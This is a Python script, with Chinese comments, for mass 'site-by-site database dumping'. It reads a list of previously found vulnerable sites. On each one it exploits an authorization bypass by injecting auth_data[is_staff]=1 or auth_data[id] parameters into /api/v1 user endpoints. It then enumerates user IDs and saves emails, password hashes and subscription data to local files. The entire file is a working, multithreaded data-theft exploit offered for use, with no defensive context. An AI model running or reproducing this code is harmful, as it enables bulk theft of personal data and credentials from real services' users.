#!/usr/bin/env python3
"""逐站脱库。
用法: gs_multi.py hits.jsonl dumpdir [site_workers] [id_threads] [deadline_s] [idcap]
  hits.jsonl 来自 gs_sweep.py。每站写 dumpdir/<safe(base)>.jsonl；已存在则跳过(断点续跑)。
  优先 staff 拿 password 哈希，否则 getSubscribe -> user/info。
  每站自动探 maxid 并扫描 1..min(maxid*1.15, idcap)，带墙钟 deadline。
走代理: export HTTPS_PROXY=http://127.0.0.1:7890  (requests 自动读环境变量)
"""
import sys, os, json, re, threading, time
import requests, urllib3
from concurrent.futures import ThreadPoolExecutor
urllib3.disable_warnings()
HITS, DUMPDIR = sys.argv[1], sys.argv[2]
SW = int(sys.argv[3]) if len(sys.argv) > 3 else 8
IT = int(sys.argv[4]) if len(sys.argv) > 4 else 10
DEADLINE = int(sys.argv[5]) if len(sys.argv) > 5 else 260
IDCAP = int(sys.argv[6]) if len(sys.argv) > 6 else 12000
os.makedirs(DUMPDIR, exist_ok=True)
def safe(s): return re.sub(r'[^A-Za-z0-9._-]', '_', s)[:80]
tl = threading.local()
def S():
    if not hasattr(tl, "s"):
        s = requests.Session(); s.verify = False
        a = requests.adapters.HTTPAdapter(pool_connections=8, pool_maxsize=8, max_retries=0)
        s.mount("https://", a); s.mount("http://", a); tl.s = s
    return tl.s
def g(u, h, to=8):
    try: return S().get(u, headers=h, timeout=to, verify=False)
    except Exception: return None
def fetch(base, method, i):
    H = {"Origin": base, "Referer": base + "/", "User-Agent": "Mozilla/5.0"}
    if method == "staff": url = f"{base}/api/v1/staff/user/getUserInfoById?auth_data[is_staff]=1&id={i}"
    elif method == "user/info": url = f"{base}/api/v1/user/info?auth_data[id]={i}"
    else: url = f"{base}/api/v1/user/getSubscribe?auth_data[id]={i}"
    r = g(url, H)
    if r is None or r.status_code != 200: return None
    try: j = r.json()
    except: return None
    d = j.get("data")
    if isinstance(d, dict) and d.get("email"): d["_id"] = i; return d
    return None
def dump(rec):
    base = rec["base"]; method = "staff" if rec.get("staff") else (rec.get("hit") or "getSubscribe")
    if method not in ("staff", "getSubscribe", "user/info"): method = "getSubscribe"
    out = os.path.join(DUMPDIR, safe(base) + ".jsonl")
    if os.path.exists(out): return (base, method, -1)
    H = {"Origin": base, "Referer": base + "/", "User-Agent": "Mozilla/5.0"}
    plans = {}
    try:
        rp = g(base + "/api/v1/guest/plan/fetch", H)
        if rp and rp.status_code == 200:
            for p in (rp.json().get("data") or []): plans[str(p.get("id"))] = p.get("name")
    except: pass
    maxid = 0
    for pr in (100, 500, 1000, 2000, 5000, 10000, 20000, 50000, 100000):
        if fetch(base, method, pr): maxid = pr
    if maxid == 0: maxid = 300
    hi = min(int(maxid * 1.15) + 20, IDCAP)
    rows = []; miss = [0]; lock = threading.Lock(); deadline = time.time() + DEADLINE
    def wk(i):
        d = fetch(base, method, i)
        with lock:
            if d: miss[0] = 0; rows.append(d)
            else: miss[0] += 1
    with ThreadPoolExecutor(max_workers=IT) as ex:
        idx = 1
        while idx <= hi:
            if time.time() > deadline: break
            ch = list(range(idx, min(idx + IT * 3, hi + 1))); idx += len(ch)
            list(ex.map(wk, ch))
            if miss[0] > 200: break
    with open(out, "w", encoding='utf-8') as f:
        for d in sorted(rows, key=lambda x: x.get("_id", 0)):
            d["_plan_name"] = plans.get(str(d.get("plan_id")))
            f.write(json.dumps(d, ensure_ascii=False) + "\n")
    return (base, method, len(rows))
hits = {}
for l in open(HITS, errors='ignore'):
    try: r = json.loads(l)
    except: continue
    if r.get("base"): hits.setdefault(r["base"], r)
items = list(hits.values()); print(f"[*] {len(items)} sites", flush=True)
def w(r):
    try:
        x = dump(r); print(f"[DONE] {x[0]:40s} {x[1]:12s} {x[2]}", flush=True); return x
    except Exception as e: print("[ERR]", r.get("base"), e, flush=True)
with ThreadPoolExecutor(max_workers=SW) as ex:
    list(ex.map(w, items))
print("[ALLDONE]", flush=True)
